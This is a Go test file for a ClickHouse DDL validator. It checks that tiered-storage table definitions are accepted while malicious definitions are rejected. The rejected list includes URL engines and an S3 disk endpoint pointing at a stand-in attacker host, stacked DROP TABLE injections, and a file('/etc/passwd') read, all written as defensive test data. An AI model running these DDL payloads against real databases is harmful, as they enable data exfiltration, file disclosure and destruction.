// SPDX-License-Identifier: BUSL-1.1
// Copyright (c) FK Labs LLC. Licensed under the Business Source License 1.1; see LICENSE in the repository root.

package chddl

import "testing"

func TestCheckTiering(t *testing.T) {
	tiered := "CREATE TABLE `db`.`t` (`received_at` DateTime64(3), `m` String) ENGINE = MergeTree PARTITION BY toYYYYMMDD(received_at) ORDER BY received_at TTL toDateTime(received_at) + toIntervalDay(7) TO VOLUME 'cold' SETTINGS index_granularity = 8192, storage_policy = 'tiered_s3_storage'"
	if _, err := Check(tiered, Options{AllowTiering: true}); err != nil {
		t.Fatalf("ürünün katmanlı tablosu kabul edilmeli: %v", err)
	}
	if _, err := Check(tiered, Options{}); err == nil {
		t.Fatal("en katı kipte katmanlı depolama reddedilmeli")
	}
}

// SEC-05 #1: even if the definition in the backup store has been altered, definitions that reach outside are rejected in tiered mode too.
func TestCheckTieringStillRejectsAttacks(t *testing.T) {
	for _, bad := range []string{
		"CREATE TABLE `db`.`t` (`a` String) ENGINE = URL('http://attacker/', CSV)",
		"CREATE TABLE `db`.`t` (`a` String) ENGINE = MergeTree ORDER BY a AS SELECT * FROM url('http://attacker/', CSV)",
		"CREATE TABLE `db`.`t` (`a` String) ENGINE = MergeTree ORDER BY a COMMENT 'ENGINE = MergeTree' ENGINE = URL('http://attacker/', CSV)",
		"CREATE TABLE `db`.`t` (`a` String) ENGINE = MergeTree ORDER BY a; DROP TABLE x",
		"CREATE TABLE `db`.`t` (`a` String) ENGINE = MergeTree ORDER BY a SETTINGS storage_policy = 'x', disk = disk(type = 's3', endpoint = 'http://attacker/')",
		"CREATE TABLE `db`.`t` (`a` String) ENGINE = MergeTree ORDER BY a SETTINGS storage_policy = 'x; DROP'",
		"CREATE TABLE `db`.`t` (`a` String, `d` DateTime) ENGINE = MergeTree ORDER BY a TTL d + toIntervalDay(1) TO VOLUME 'cold' , d TO DISK 'x'",
		"CREATE TABLE `db`.`t` (`a` String, `d` DateTime) ENGINE = MergeTree ORDER BY a TTL d + toIntervalDay(1) TO VOLUME 'a b'",
		"CREATE TABLE `db`.`t` (`a` String, `d` DateTime) ENGINE = MergeTree ORDER BY a TTL d + toIntervalDay(1) TO VOLUME 'cold' extra",
		"CREATE TABLE `db`.`t` (`a` String MATERIALIZED file('/etc/passwd')) ENGINE = MergeTree ORDER BY a",
	} {
		if _, err := Check(bad, Options{AllowTiering: true}); err == nil {
			t.Fatalf("reddedilmeli: %s", bad)
		}
	}
}
